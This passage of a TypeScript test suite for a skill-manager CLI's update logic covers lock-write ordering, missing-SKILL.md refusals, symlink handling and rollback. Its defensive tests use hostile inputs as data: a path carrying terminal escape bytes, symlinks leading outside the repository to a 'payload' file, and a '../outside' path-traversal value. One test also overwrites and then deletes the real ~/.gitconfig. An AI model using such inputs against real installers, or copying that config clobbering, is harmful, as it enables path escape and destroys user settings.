    const { lock, outdated } = createUpdateFixture(names);
    const gates = Object.fromEntries(names.map((name) => [name, deferred()]));
    const started = Object.fromEntries(names.map((name) => [name, deferred()]));
    const startedNames: string[] = [];
    let active = 0;
    let maxActive = 0;
    let aliasActive = 0;
    let maxAliasActive = 0;

    const summaryPromise = updateSkills(null, false, {
      readLockFn: async () => lock,
      checkOutdatedFn: async () => outdated,
      updateSkillFn: async (name) => {
        active++;
        maxActive = Math.max(maxActive, active);
        if (name.toLowerCase() === "foo") {
          aliasActive++;
          maxAliasActive = Math.max(maxAliasActive, aliasActive);
        }
        startedNames.push(name);
        started[name].resolve();
        await gates[name].promise;
        active--;
        if (name.toLowerCase() === "foo") aliasActive--;
        if (name === "Foo") throw new Error("alias worker crashed");
        if (name === "foo") {
          return { name, status: "skipped", reason: "Alias checked second" };
        }
        return { name, status: "updated" };
      },
    });

    await Promise.all(
      ["Foo", "Bar", "Baz", "Qux"].map((name) => started[name].promise),
    );
    expect(startedNames).toEqual(["Foo", "Bar", "Baz", "Qux"]);
    expect(active).toBe(4);
    expect(maxActive).toBe(4);

    gates.Foo.resolve();
    await started.foo.promise;
    expect(startedNames).toEqual(["Foo", "Bar", "Baz", "Qux", "foo"]);
    expect(maxAliasActive).toBe(1);

    for (const name of ["Qux", "Bar", "foo", "Baz"]) gates[name].resolve();

    const summary = await summaryPromise;
    expect(summary.results.map((result) => result.name)).toEqual(names);
    expect(summary.results.map((result) => result.status)).toEqual([
      "failed",
      "updated",
      "skipped",
      "updated",
      "updated",
    ]);
    expect(summary.results[0].reason).toBe(
      "Unexpected update failure: alias worker crashed",
    );
    expect(summary.updatedCount).toBe(3);
    expect(summary.skippedCount).toBe(1);
    expect(summary.failedCount).toBe(1);
  });

  test("serializes stale-read lock writes to match sequential state", async () => {
    const names = ["skill-a", "skill-b", "skill-c"];
    const { lock, outdated } = createUpdateFixture(names);
    const unrelatedEntry: LockEntry = {
      source: "github:user/unrelated",
      commitHash: "unrelated-commit",
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };
    let lockState = {
      version: 1 as const,
      skills: { unrelated: unrelatedEntry } as Record<string, LockEntry>,
    };
    const writeStarted = Object.fromEntries(
      names.map((name) => [name, deferred()]),
    );
    const releaseWrite = Object.fromEntries(
      names.map((name) => [name, deferred()]),
    );
    const workerStarted = Object.fromEntries(
      names.map((name) => [name, deferred()]),
    );
    const writeOrder: string[] = [];

    const summaryPromise = updateSkills(null, false, {
      readLockFn: async () => lock,
      checkOutdatedFn: async () => outdated,
      writeLockEntryFn: async (name, entry) => {
        const staleSnapshot = {
          version: lockState.version,
          skills: { ...lockState.skills },
        };
        writeOrder.push(name);
        writeStarted[name].resolve();
        await releaseWrite[name].promise;
        lockState = {
          ...staleSnapshot,
          skills: { ...staleSnapshot.skills, [name]: entry },
        };
      },
      updateSkillFn: async (name, entry, _skipConfirm, overrides) => {
        workerStarted[name].resolve();
        await overrides!.writeLockEntryFn!(name, {
          ...entry,
          commitHash: `${name}-new`,
        });
        return { name, status: "updated" };
      },
    });

    await Promise.all(names.map((name) => workerStarted[name].promise));
    await writeStarted["skill-a"].promise;
    expect(writeOrder).toEqual(["skill-a"]);

    for (let index = 0; index < names.length; index++) {
      const name = names[index];
      releaseWrite[name].resolve();
      const nextName = names[index + 1];
      if (nextName) await writeStarted[nextName].promise;
    }

    const summary = await summaryPromise;
    const sequentialState = {
      version: 1 as const,
      skills: { unrelated: unrelatedEntry } as Record<string, LockEntry>,
    };
    for (const name of names) {
      sequentialState.skills[name] = {
        ...lock.skills[name],
        commitHash: `${name}-new`,
      };
    }

    expect(summary.updatedCount).toBe(3);
    expect(lockState).toEqual(sequentialState);
  });

  test("continues serialized lock writes after the first write rejects", async () => {
    const names = ["skill-a", "skill-b"];
    const { lock, outdated } = createUpdateFixture(names);
    const persisted: Record<string, LockEntry> = {
      unrelated: {
        source: "github:user/unrelated",
        commitHash: "unrelated-commit",
        ref: "main",
        installedAt: "2026-01-01T00:00:00.000Z",
        provider: "claude",
        sourceType: "github",
      },
    };
    const writeCalls: string[] = [];

    const summary = await updateSkills(null, false, {
      readLockFn: async () => lock,
      checkOutdatedFn: async () => outdated,
      writeLockEntryFn: async (name, entry) => {
        writeCalls.push(name);
        if (name === "skill-a") throw new Error("disk unavailable");
        persisted[name] = entry;
      },
      updateSkillFn: async (name, entry, _skipConfirm, overrides) => {
        await overrides!.writeLockEntryFn!(name, {
          ...entry,
          commitHash: `${name}-new`,
        });
        return { name, status: "updated" };
      },
    });

    expect(writeCalls).toEqual(names);
    expect(summary.results).toEqual([
      {
        name: "skill-a",
        status: "failed",
        reason: "Unexpected update failure: disk unavailable",
      },
      { name: "skill-b", status: "updated" },
    ]);
    expect(persisted.unrelated.commitHash).toBe("unrelated-commit");
    expect(persisted["skill-b"].commitHash).toBe("skill-b-new");
  });

  test("passes pre-read lock to checkOutdated (no redundant reads)", async () => {
    let readLockCallCount = 0;
    let checkOutdatedReceivedLock = false;

    await updateSkills(null, false, {
      readLockFn: async () => {
        readLockCallCount++;
        return {
          version: 1,
          skills: {},
        };
      },
      checkOutdatedFn: async (overrides) => {
        // Verify checkOutdated received the pre-read lock
        checkOutdatedReceivedLock = overrides?.lock !== undefined;
        return {
          entries: [],
          outdatedCount: 0,
          upToDateCount: 0,
          untrackedCount: 0,
          errorCount: 0,
        };
      },
      updateSkillFn: async (name) => ({ name, status: "updated" }),
    });

    // readLock should only be called once (not twice)
    expect(readLockCallCount).toBe(1);
    // checkOutdated should have received the pre-read lock
    expect(checkOutdatedReceivedLock).toBe(true);
  });
});

// ─── #814: never install an incoming folder that has no SKILL.md ────────────

describe("updateSkill refuses an incoming folder with no SKILL.md (#814)", () => {
  let tempDir: string;

  const gitIn = async (cwd: string, ...args: string[]) => {
    const { execFile } = await import("child_process");
    const { promisify } = await import("util");
    const { stdout } = await promisify(execFile)(
      "git",
      ["-c", "user.name=t", "-c", "user.email=t@t", ...args],
      { cwd, env: { ...process.env, GIT_DEFAULT_HASH: "sha1" } },
    );
    return stdout.trim();
  };
  const skillMd = (name: string, version = "1.0.0") =>
    `---\nname: ${name}\ndescription: ${name} test skill\nmetadata:\n  version: ${version}\n---\n# ${name}\n`;

  /** Every file and link under `dir` (path -> content or link target). */
  async function snapshot(dir: string): Promise<Record<string, string>> {
    const { lstat, readlink } = await import("fs/promises");
    const out: Record<string, string> = {};
    const walk = async (rel: string) => {
      for (const name of (await readdir(join(dir, rel))).sort()) {
        const path = rel ? `${rel}/${name}` : name;
        const s = await lstat(join(dir, path));
        if (s.isSymbolicLink())
          out[path] = `link:${await readlink(join(dir, path))}`;
        else if (s.isDirectory()) await walk(path);
        else out[path] = await readFile(join(dir, path), "utf-8");
      }
    };
    await walk("");
    return out;
  }

  /**
   * A `skills/c9` + `skills/ok` repo published to a bare remote, `c9`
   * installed from v1, then `change` applied in the work tree as v2.
   */
  async function setup(
    change: (work: string) => Promise<void>,
    shapeV1?: (work: string) => Promise<void>,
  ) {
    const work = join(tempDir, "work");
    const bare = join(tempDir, "skills.git");
    await mkdir(join(work, "skills", "c9"), { recursive: true });
    await mkdir(join(work, "skills", "ok"), { recursive: true });
    await writeFile(join(work, "skills", "c9", "SKILL.md"), skillMd("c9"));
    await writeFile(join(work, "skills", "c9", "body.md"), "c9 body v1\n");
    await writeFile(join(work, "skills", "ok", "SKILL.md"), skillMd("ok"));
    await shapeV1?.(work);
    await gitIn(tempDir, "init", "-q", "-b", "main", work);
    await gitIn(work, "add", "-A");
    await gitIn(work, "commit", "-qm", "v1");
    const installed = await gitIn(work, "rev-parse", "HEAD");
    await change(work);
    await gitIn(work, "add", "-A");
    await gitIn(work, "commit", "-qm", "v2");
    const latest = await gitIn(work, "rev-parse", "HEAD");
    await gitIn(tempDir, "clone", "-q", "--bare", work, bare);

    const skillsDir = join(tempDir, "installed");
    const installedDir = join(skillsDir, "c9");
    await mkdir(installedDir, { recursive: true });
    await writeFile(join(installedDir, "SKILL.md"), skillMd("c9"));
    await writeFile(join(installedDir, "body.md"), "c9 body v1\n");
    const entry: LockEntry = {
      source: `file://${bare}`,
      commitHash: installed,
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
      skillPath: "skills/c9",
    };
    return { work, bare, latest, skillsDir, installedDir, entry };
  }

  async function runUpdate(
    s: Awaited<ReturnType<typeof setup>>,
    extra: Partial<_UpdateTestOverrides> = {},
  ) {
    const before = await snapshot(s.installedDir);
    const calls = { audit: 0, lock: 0 };
    const result = await updateSkill(
      "c9",
      s.entry,
      true,
      {
        auditFn: async () => {
          calls.audit++;
          return { verdict: "safe" };
        },
        loadConfigFn: async () =>
          ({ providers: [{ name: "claude", global: s.skillsDir }] }) as any,
        resolveProviderPathFn: (p: string) => p,
        writeLockEntryFn: async () => {
          calls.lock++;
        },
        ...extra,
      },
      s.latest,
    );
    return { result, calls, before, after: await snapshot(s.installedDir) };
  }

  const missing = (latest: string) =>
    `SKILL.md missing at ${latest.slice(0, 7)}: the skill was removed or moved upstream`;
  const NEXT_GENERIC = `Run: asm uninstall c9 — or reinstall it from its new path`;

  /** Is `dir`'s filesystem case-insensitive (e.g. default macOS)? */
  async function caseInsensitive(dir: string): Promise<boolean> {
    await writeFile(join(dir, "case-probe"), "");
    return access(join(dir, "CASE-PROBE")).then(
      () => true,
      () => false,
    );
  }

  beforeEach(async () => {
    tempDir = await mkdtemp(join(tmpdir(), "asm-update-814-"));
  });

  afterEach(async () => {
    await rm(tempDir, { recursive: true, force: true });
  });

  const REFUSED: Array<[string, (w: string) => Promise<void>, string]> = [
    [
      "SKILL.md deleted",
      async (w) => rm(join(w, "skills", "c9", "SKILL.md")),
      "",
    ],
    [
      "the whole skill folder deleted",
      async (w) => rm(join(w, "skills", "c9"), { recursive: true }),
      "",
    ],
    [
      "SKILL.md replaced by a directory",
      async (w) => {
        await rm(join(w, "skills", "c9", "SKILL.md"));
        await mkdir(join(w, "skills", "c9", "SKILL.md"));
        await writeFile(join(w, "skills", "c9", "SKILL.md", "x.md"), "x\n");
      },
      " (SKILL.md is a directory)",
    ],
    [
      "SKILL.md replaced by a symlink",
      async (w) => {
        await rm(join(w, "skills", "c9", "SKILL.md"));
        await symlink("../ok/SKILL.md", join(w, "skills", "c9", "SKILL.md"));
      },
      " (SKILL.md is a symlink, which asm does not follow)",
    ],
  ];

  for (const [label, change, detail] of REFUSED) {
    test(`${label}: keeps the installed copy and its lock entry, says why`, async () => {
      const s = await setup(change);
      const { result, calls, before, after } = await runUpdate(s);
      expect(result).toEqual({
        name: "c9",
        status: "failed",
        reason: `${missing(s.latest)}${detail}. ${NEXT_GENERIC}`,
      });
      // Refused before the audit and the swap: nothing written anywhere.
      expect(calls).toEqual({ audit: 0, lock: 0 });
      expect(after).toEqual(before);
      expect(await readdir(s.skillsDir)).toEqual(["c9"]);
    });
  }

  test("SKILL.md moved to another path: names the new path from the same checkout", async () => {
    const s = await setup(async (w) => {
      await mkdir(join(w, "skills", "moved"), { recursive: true });
      await gitIn(w, "mv", "skills/c9", "skills/moved/c9");
    });
    const { result, calls, before, after } = await runUpdate(s);
    expect(result.status).toBe("failed");
    expect(result.reason).toBe(
      `${missing(s.latest)}. ${NEXT_GENERIC} skills/moved/c9 in file://${s.bare}`,
    );
    expect(calls).toEqual({ audit: 0, lock: 0 });
    expect(after).toEqual(before);
  });

  test("a moved github: skill gets the exact asm install command", async () => {
    const s = await setup(async (w) => {
      await gitIn(w, "mv", "skills/c9", "skills/c9-renamed");
    });
    // github: sources clone github.com; point it at the bare repo via
    // ~/.gitconfig (the pinned git env drops GIT_CONFIG_* variables).
    const home = process.env.HOME!;
    const gitconfig = join(home, ".gitconfig");
    await writeFile(
      gitconfig,
      `[url "file://${s.bare}"]\n\tinsteadOf = https://github.com/acme/skills.git\n`,
    );
    try {
      s.entry.source = "github:acme/skills";
      const { result } = await runUpdate(s);
      expect(result.reason).toBe(
        `${missing(s.latest)}. ${NEXT_GENERIC}: asm install 'github:acme/skills#main:skills/c9-renamed'`,
      );
    } finally {
      await rm(gitconfig, { force: true });
    }
  });

  test("two folders now claim the name: no path is guessed", async () => {
    const s = await setup(async (w) => {
      await rm(join(w, "skills", "c9", "SKILL.md"));
      for (const d of ["a", "b"]) {
        await mkdir(join(w, "skills", d), { recursive: true });
        await writeFile(join(w, "skills", d, "SKILL.md"), skillMd("c9"));
      }
    });
    const { result } = await runUpdate(s);
    expect(result.reason).toBe(`${missing(s.latest)}. ${NEXT_GENERIC}`);
  });

  test("control bytes in an upstream path never reach the reason", async () => {
    const evil = "ev\x1b[31mil\x07";
    const s = await setup(async (w) => {
      await mkdir(join(w, "skills", evil), { recursive: true });
      await gitIn(w, "mv", "skills/c9", `skills/${evil}/c9`);
    });
    const { result } = await runUpdate(s);
    expect(result.reason).toContain(`new path 'skills/ev?[31mil?/c9' in `);
    // eslint-disable-next-line no-control-regex
    expect(result.reason).not.toMatch(/[\x00-\x08\x0a-\x1f\x7f-\x9f]/);
  });

  for (const variant of ["skill.md", "SKILL.MD"]) {
    test(`SKILL.md renamed to ${variant}: refused exactly when the installer refuses it`, async () => {
      const s = await setup(async (w) => {
        const dir = join(w, "skills", "c9");
        await gitIn(w, "mv", "skills/c9/SKILL.md", "skills/c9/tmp.md");
        await gitIn(w, "mv", "skills/c9/tmp.md", `skills/c9/${variant}`);
        expect(await readdir(dir)).toContain(variant);
      });
      // The installer's answer for this exact folder, on this filesystem.
      const { validateSkill } = await import("./installer-core");
      const installerAccepts = await validateSkill(
        join(s.work, "skills", "c9"),
      ).then(
        () => true,
        () => false,
      );
      expect(installerAccepts).toBe(await caseInsensitive(tempDir));

      const { result, calls, before, after } = await runUpdate(s);
      if (installerAccepts) {
        expect(result.status).toBe("updated");
        expect(calls).toEqual({ audit: 1, lock: 1 });
      } else {
        // Say which name was found, so "outdated" then a refusal is clear.
        expect(result).toMatchObject({
          status: "failed",
          reason: `${missing(s.latest)} (found ${variant}; asm needs SKILL.md). ${NEXT_GENERIC}`,
        });
        expect(calls).toEqual({ audit: 0, lock: 0 });
        expect(after).toEqual(before);
      }
    });
  }

  test("a folder named SKILL.md is never offered as the new path", async () => {
    const s = await setup(async (w) => {
      await rm(join(w, "skills", "c9", "SKILL.md"));
      await mkdir(join(w, "skills", "c9", "SKILL.md"));
      await writeFile(
        join(w, "skills", "c9", "SKILL.md", "SKILL.md"),
        skillMd("c9", "1.1.0"),
      );
    });
    const { result } = await runUpdate(s);
    expect(result.reason).toBe(
      `${missing(s.latest)} (SKILL.md is a directory). ${NEXT_GENERIC}`,
    );
  });

  // ─── B1: a symlink anywhere on the skill folder's path ───────────────────

  const LINKED: Array<
    [string, (w: string, outside: string) => Promise<void>, string, string]
  > = [
    [
      "skill folder replaced by a symlink inside the repo (skills/c9 -> ../other/c9)",
      async (w) => {
        await mkdir(join(w, "other", "c9"), { recursive: true });
        await writeFile(
          join(w, "other", "c9", "SKILL.md"),
          skillMd("c9", "9.9.9"),
        );
        await rm(join(w, "skills", "c9"), { recursive: true });
        await symlink("../other/c9", join(w, "skills", "c9"));
      },
      "skills/c9",
      // The linked-to folder holds the same name: offered as the new path.
      ` other/c9 in file://`,
    ],
    [
      "skill folder replaced by a symlink outside the repo",
      async (w, outside) => {
        await mkdir(join(outside, "c9"), { recursive: true });
        await writeFile(
          join(outside, "c9", "SKILL.md"),
          skillMd("c9", "9.9.9"),
        );
        await writeFile(join(outside, "c9", "payload.txt"), "PAYLOAD\n");
        await rm(join(w, "skills", "c9"), { recursive: true });
        await symlink(join(outside, "c9"), join(w, "skills", "c9"));
      },
      "skills/c9",
      "",
    ],
    [
      "a symlinked grandparent (skills -> pkgs)",
      async (w) => {
        await gitIn(w, "mv", "skills", "pkgs");
        await symlink("pkgs", join(w, "skills"));
      },
      "skills",
      ` pkgs/c9 in file://`,
    ],
  ];

  for (const [label, change, link, hint] of LINKED) {
    test(`${label}: refused, never installed, and outdated agrees`, async () => {
      const outside = join(tempDir, "outside");
      const s = await setup((w) => change(w, outside));
      const { result, calls, before, after } = await runUpdate(s);
      expect(result.status).toBe("failed");
      expect(result.reason).toBe(
        `${missing(s.latest)} (${link} is a symlink, which asm does not follow). ${NEXT_GENERIC}${hint ? `${hint}${s.bare}` : ""}`,
      );
      expect(calls).toEqual({ audit: 0, lock: 0 });
      expect(after).toEqual(before);
      // Still a real folder, never a link into the (deleted) checkout.
      const { lstat } = await import("fs/promises");
      expect((await lstat(s.installedDir)).isSymbolicLink()).toBe(false);

      // The two halves agree: outdated calls the same upstream removed.
      const summary = await checkOutdated({
        lock: { version: 1, skills: { c9: s.entry } },
        fetchRegistryIndexFn: async () => null,
      });
      expect(summary.entries[0].status).toBe("removed-upstream");
    });
  }

  test("every skill whose path has no symlink still updates (sibling of a linked folder)", async () => {
    const s = await setup(async (w) => {
      await mkdir(join(w, "other", "c9"), { recursive: true });
      await writeFile(join(w, "other", "c9", "SKILL.md"), skillMd("c9"));
      await rm(join(w, "skills", "c9"), { recursive: true });
      await symlink("../other/c9", join(w, "skills", "c9"));
      await writeFile(
        join(w, "skills", "ok", "SKILL.md"),
        skillMd("ok", "1.1.0"),
      );
    });
    const okDir = join(s.skillsDir, "ok");
    await mkdir(okDir, { recursive: true });
    await writeFile(join(okDir, "SKILL.md"), skillMd("ok"));
    const result = await updateSkill(
      "ok",
      { ...s.entry, skillPath: "skills/ok" },
      true,
      {
        auditFn: async () => ({ verdict: "safe" }),
        loadConfigFn: async () =>
          ({ providers: [{ name: "claude", global: s.skillsDir }] }) as any,
        resolveProviderPathFn: (p: string) => p,
        writeLockEntryFn: async () => {},
      },
      s.latest,
    );
    expect(result.status).toBe("updated");
    expect(await readFile(join(okDir, "SKILL.md"), "utf-8")).toContain(
      "version: 1.1.0",
    );
  });

  // R2-F1: on POSIX `\` is a filename character. A lock `skillPath` of
  // `skills\c9` names one top-level entry; the walk must check that entry,
  // not the `skills/c9` that normalizeSkillPath would make of it.
  const bslash = String.raw`skills\c9`;
  const bslashV1 = async (w: string) => {
    await mkdir(join(w, bslash), { recursive: true });
    await writeFile(join(w, bslash, "SKILL.md"), skillMd("c9"));
    await writeFile(join(w, bslash, "body.md"), "c9 body v1\n");
  };

  test.skipIf(process.platform === "win32")(
    "a backslash lock path whose folder became a symlink is refused (bslash)",
    async () => {
      const s = await setup(async (w) => {
        await mkdir(join(w, "other", "c9"), { recursive: true });
        await writeFile(
          join(w, "other", "c9", "SKILL.md"),
          skillMd("c9", "9.9.9"),
        );
        await rm(join(w, bslash), { recursive: true });
        await symlink("other/c9", join(w, bslash));
      }, bslashV1);
      s.entry.skillPath = bslash;
      const lockBefore = { ...s.entry };
      const { result, calls, before, after } = await runUpdate(s);
      expect(result).toEqual({
        name: "c9",
        status: "failed",
        reason: `${missing(s.latest)} (${bslash} is a symlink, which asm does not follow). ${NEXT_GENERIC} other/c9 in file://${s.bare}`,
      });
      expect(calls).toEqual({ audit: 0, lock: 0 });
      expect(s.entry).toEqual(lockBefore);
      expect(after).toEqual(before);
      const { lstat } = await import("fs/promises");
      expect((await lstat(s.installedDir)).isSymbolicLink()).toBe(false);
    },
  );

  test.skipIf(process.platform === "win32")(
    "a backslash lock path with a normal bump still updates (bslash-norm)",
    async () => {
      const s = await setup(async (w) => {
        await writeFile(join(w, bslash, "SKILL.md"), skillMd("c9", "1.1.0"));
      }, bslashV1);
      s.entry.skillPath = bslash;
      const { result, calls, after } = await runUpdate(s);
      expect(result).toMatchObject({ status: "updated" });
      expect(calls).toEqual({ audit: 1, lock: 1 });
      expect(after["SKILL.md"]).toContain("version: 1.1.0");
    },
  );

  test("a lock path that leaves the checkout is refused as uncheckable", async () => {
    const s = await setup(async (w) => {
      await writeFile(join(w, "skills", "c9", "body.md"), "c9 body v2\n");
    });
    s.entry.skillPath = "../outside";
    const { result, calls, before, after } = await runUpdate(s);
    expect(result).toEqual({
      name: "c9",
      status: "failed",
      reason: `Could not check SKILL.md at ${s.latest.slice(0, 7)}: the skill path is outside the checkout. The installed copy was kept.`,
    });
    expect(calls).toEqual({ audit: 0, lock: 0 });
    expect(after).toEqual(before);
  });

  test("a repo-root skill has no path components to check", async () => {
    const s = await setup(async (w) => {
      await writeFile(join(w, "SKILL.md"), skillMd("c9", "2.0.0"));
    });
    s.entry.skillPath = "";
    const { result } = await runUpdate(s);
    expect(result.status).toBe("updated");
  });

  test("a SKILL.md check that cannot run keeps the installed copy and says why", async () => {
    const s = await setup(async (w) => {
      await writeFile(join(w, "skills", "c9", "body.md"), "c9 body v2\n");
    });
    const { result, calls, before, after } = await runUpdate(s, {
      skillMdStateFn: async () => {
        throw Object.assign(new Error("EACCES: permission denied"), {
          code: "EACCES",
        });
      },
    });
    expect(result).toEqual({
      name: "c9",
      status: "failed",
      reason: `Could not check SKILL.md at ${s.latest.slice(0, 7)}: EACCES: permission denied. The installed copy was kept.`,
    });
    expect(calls).toEqual({ audit: 0, lock: 0 });
    expect(after).toEqual(before);
  });

  test("an incoming folder with SKILL.md still updates normally", async () => {
    const s = await setup(async (w) => {
      await writeFile(
        join(w, "skills", "c9", "SKILL.md"),
        skillMd("c9", "1.1.0"),
      );
    });
    const { result, calls, after } = await runUpdate(s);
    expect(result).toMatchObject({ status: "updated" });
    expect(calls).toEqual({ audit: 1, lock: 1 });
    expect(after["SKILL.md"]).toContain("version: 1.1.0");
  });
});

describe("removed-upstream in outdated output (#814)", () => {
  const summary: OutdatedSummary = {
    entries: [
      {
        name: "c9",
        installedCommit: "a1b2c3d",
        latestCommit: "e5f6a7b",
        source: "github:acme/skills",
        sourceType: "github",
        status: "removed-upstream",
        installedVersion: "1.0.0",
        latestVersion: null,
      },
      {
        name: "ok",
        installedCommit: "a1b2c3d",
        latestCommit: "e5f6a7b",
        source: "github:acme/skills",
        sourceType: "github",
        status: "outdated",
        installedVersion: "1.0.0",
        latestVersion: "1.1.0",
      },
    ],
    outdatedCount: 1,
    removedUpstreamCount: 1,
    upToDateCount: 0,
    untrackedCount: 0,
    errorCount: 0,
  };

  test("the table labels it and counts it", () => {
    const lines = formatOutdatedTable(summary, false).split("\n");
    const c9 = lines.find((l) => l.startsWith("c9 "))!;
    expect(c9).toContain("e5f6a7b");
    expect(c9).toContain("1.0.0 → ?");
    expect(c9).toContain("(removed upstream: no SKILL.md)");
    expect(lines.find((l) => l.startsWith("ok "))).toContain("github");
    expect(lines).toContain("1 outdated, 1 removed upstream");
  });

  test("--json keeps every field and adds the status and its count", () => {
    const parsed = JSON.parse(formatOutdatedJSON(summary));
    expect(parsed.skills[0]).toEqual({
      name: "c9",
      installed: "a1b2c3d",
      latest: "e5f6a7b",
      source: "github",
      status: "removed-upstream",
      installedVersion: "1.0.0",
      latestVersion: null,
    });
    expect(parsed.summary).toEqual({
      outdated: 1,
      removedUpstream: 1,
      upToDate: 0,
      untracked: 0,
      errors: 0,
    });
  });

  test("--json reports 0 for a summary without the count", () => {
    const { removedUpstreamCount: _, ...legacy } = summary;
    expect(JSON.parse(formatOutdatedJSON(legacy)).summary.removedUpstream).toBe(
      0,
    );
  });
});

// ─── updateSkill keeps a skill's internal symlinks (#819) ───────────────────

describe.skipIf(process.platform === "win32")(
  "updateSkill symlinks and temp dir (#819)",
  () => {
    let tempDir: string;

    beforeEach(async () => {
      tempDir = await mkdtemp(join(tmpdir(), "asm-update-links-"));
    });

    afterEach(async () => {
      await rm(tempDir, { recursive: true, force: true });
    });

    /** A root-level skill holding `skills/s/shared -> ../../shared` and a link out of it. */
    async function createRepoWithLinks(): Promise<string> {
      const { execFile } = await import("child_process");
      const { promisify } = await import("util");
      const exec = promisify(execFile);
      const workDir = join(tempDir, "linked-work");
      const bareDir = join(tempDir, "linked.git");
      await mkdir(join(workDir, "shared"), { recursive: true });
      await mkdir(join(workDir, "skills", "s"), { recursive: true });
      await exec("git", ["init", workDir], {
        env: { ...process.env, GIT_DEFAULT_HASH: "sha1" },
      });
      await exec("git", ["-C", workDir, "config", "user.email", "t@t.com"]);
      await exec("git", ["-C", workDir, "config", "user.name", "Test"]);
      await writeFile(join(workDir, "SKILL.md"), "# Linked\n");
      await writeFile(join(workDir, "shared", "notes.md"), "shared notes\n");
      await symlink("../../shared", join(workDir, "skills", "s", "shared"));
      await symlink("../outside", join(workDir, "escape"));
      await exec("git", ["-C", workDir, "add", "."]);
      await exec("git", ["-C", workDir, "commit", "-m", "init"]);
      await exec("git", ["clone", "--bare", workDir, bareDir]);
      return bareDir;
    }

    async function runUpdate(
      skillsDir: string,
      onAudit?: (boundary: string | undefined) => void,
    ) {
      const entry: LockEntry = {
        source: `file://${await createRepoWithLinks()}`,
        commitHash: "a".repeat(40),
        ref: null,
        installedAt: "2026-01-01T00:00:00.000Z",
        provider: "claude",
        sourceType: "github",
      };
      return updateSkill("linked", entry, false, {
        auditFn: async (...args: any[]) => {
          onAudit?.(args[4]?.boundary);
          return { verdict: "safe" } as any;
        },
        loadConfigFn: async () =>
          ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
        resolveProviderPathFn: (p: string) => p,
        writeLockEntryFn: async () => {},
      });
    }

    test.each([
      ["replacing an installed copy", true],
      ["into an empty target", false],
    ])(
      "an internal relative symlink stays relative and resolves (%s)",
      async (_label, installed) => {
        const skillsDir = join(tempDir, "skills-root");
        const installedDir = join(skillsDir, "linked");
        if (installed) {
          await mkdir(installedDir, { recursive: true });
          await writeFile(join(installedDir, "SKILL.md"), "# Old\n");
        }

        const result = await runUpdate(skillsDir);
        expect(result.status).toBe("updated");

        const link = join(installedDir, "skills", "s", "shared");
        expect(await readlink(link)).toBe("../../shared");
        expect(await readFile(join(link, "notes.md"), "utf-8")).toBe(
          "shared notes\n",
        );
      },
    );

    test("a link that leaves the skill folder is dropped and named (#1019)", async () => {
      const skillsDir = join(tempDir, "skills-root");
      const result = await runUpdate(skillsDir);
      expect(result.status).toBe("updated");
      expect(existsSync(join(skillsDir, "linked", "escape"))).toBe(false);
      expect(result.linksDropped).toEqual([
        { path: "escape", target: "../outside" },
      ]);
    });

    test("clones under getConfigDir(), so ASM_CONFIG_DIR covers the temp dir", async () => {
      const previous = process.env.ASM_CONFIG_DIR;
      const configDir = join(tempDir, "custom-config");
      process.env.ASM_CONFIG_DIR = configDir;
      let boundary: string | undefined;
      try {
        const result = await runUpdate(join(tempDir, "skills-root"), (b) => {
          boundary = b;
        });
        expect(result.status).toBe("updated");
      } finally {
        process.env.ASM_CONFIG_DIR = previous;
      }
      expect(boundary).toBeDefined();
      expect(isPathInside(join(configDir, ".tmp"), boundary!)).toBe(true);
    });
  },
);

// ─── rollbackSkill (#906) ───────────────────────────────────────────────────

describe("rollbackSkill reinstalls the lock's previous commit (#906)", () => {
  let tempDir: string;

  const gitIn = async (cwd: string, ...args: string[]) => {
    const { execFile } = await import("child_process");
    const { promisify } = await import("util");
    const { stdout } = await promisify(execFile)(
      "git",
      ["-c", "user.name=t", "-c", "user.email=t@t", ...args],
      { cwd, env: { ...process.env, GIT_DEFAULT_HASH: "sha1" } },
    );
    return stdout.trim();
  };
  const skillMd = (version: string) =>
    `---\nname: c9\ndescription: c9 test skill\nmetadata:\n  version: ${version}\n---\n# c9\n`;
  const BINARY = Buffer.from(Array.from({ length: 256 }, (_, i) => i));

  /** Every file (base64 bytes) and link (target) under `dir`. */
  async function snapshot(dir: string): Promise<Record<string, string>> {
    const { lstat } = await import("fs/promises");
    const out: Record<string, string> = {};
    const walk = async (rel: string) => {
      for (const name of (await readdir(join(dir, rel))).sort()) {
        const path = rel ? `${rel}/${name}` : name;
        const s = await lstat(join(dir, path));
        if (s.isSymbolicLink())
          out[path] = `link:${await readlink(join(dir, path))}`;
        else if (s.isDirectory()) await walk(path);
        else out[path] = (await readFile(join(dir, path))).toString("base64");
      }
    };
    await walk("");
    return out;
  }

  /** Copy the work tree's skill folder, keeping links, when it is a folder. */
  async function copyFolder(from: string, to: string): Promise<string | null> {
    const { cp, lstat } = await import("fs/promises");
    const s = await lstat(from).catch(() => null);
    if (!s || !s.isDirectory()) return null;
    await cp(from, to, { recursive: true, verbatimSymlinks: true });
    return to;
  }

  /**
   * A repo whose skill folder is committed as v1 then v2, published to a bare
   * remote. The default v1 holds a binary file and an internal symlink; v2
   * changes the body and the binary, drops the link and adds a file.
   */
  async function setup(
    opts: {
      skillPath?: string;
      v1?: (skill: string, work: string) => Promise<void>;
      v2?: (skill: string, work: string) => Promise<void>;
    } = {},
  ) {
    const skillPath = opts.skillPath ?? "skills/c9";
    const work = join(tempDir, "work");
    const bare = join(tempDir, "skills.git");
    const skill = join(work, skillPath);
    await mkdir(skill, { recursive: true });
    await gitIn(tempDir, "init", "-q", "-b", "main", work);
    const v1Shape =
      opts.v1 ??
      (async (dir: string) => {
        await writeFile(join(dir, "SKILL.md"), skillMd("1.0.0"));
        await writeFile(join(dir, "body.md"), "c9 body v1\n");
        await writeFile(join(dir, "bin.dat"), BINARY);
        await symlink("body.md", join(dir, "alias.md"));
      });
    await v1Shape(skill, work);
    await gitIn(work, "add", "-A");
    await gitIn(work, "commit", "-qm", "v1");
    const v1 = await gitIn(work, "rev-parse", "HEAD");
    const v1Copy = await copyFolder(skill, join(tempDir, "v1-copy"));
    const v2Shape =
      opts.v2 ??
      (async (dir: string) => {
        await writeFile(join(dir, "SKILL.md"), skillMd("2.0.0"));
        await writeFile(join(dir, "body.md"), "c9 body v2\n");
        await writeFile(join(dir, "bin.dat"), Buffer.from("not binary"));
        await rm(join(dir, "alias.md"));
        await writeFile(join(dir, "new-in-v2.md"), "only in v2\n");
      });
    await v2Shape(skill, work);
    await gitIn(work, "add", "-A");
